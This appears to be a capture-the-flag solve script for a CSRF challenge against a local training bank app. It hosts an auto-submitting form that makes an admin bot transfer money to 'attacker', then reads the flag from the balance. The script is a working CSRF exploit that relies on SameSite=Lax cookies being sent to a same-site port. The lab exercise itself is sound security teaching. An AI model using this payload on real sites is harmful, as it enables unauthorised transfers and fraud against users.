"""14 CSRF: auto-submitting form hosted on the attacker's page.

Attacker page origin: http://localhost:5001  Victim: http://localhost:5000
Different ORIGIN (port differs) but the same SITE (localhost), so SameSite=Lax
cookies are still attached to the cross-origin POST.
"""
import requests
from common import BASE, step, show, admin_bot, host_page, find_flag, done

step("Transfer endpoint: POST form, cookie auth, no CSRF token, no Origin check")
r = requests.post(f"{BASE}/bank/transfer", data={"to": "attacker", "amount": "1000"})
show("unauthenticated attempt", f"{r.status_code} {r.text}")

html = f"""<html><body>
<form id="f" action="{BASE}/bank/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.getElementById('f').submit()</script>
</body></html>"""
url = host_page("csrf.html", html)
show("attacker page", url)

show("balance before", requests.get(f"{BASE}/bank/balance", params={"user": "attacker"}).json())
show("bot", admin_bot("14", url))
r = requests.get(f"{BASE}/bank/balance", params={"user": "attacker"})
show("balance after", r.json())
done(find_flag(r.text))
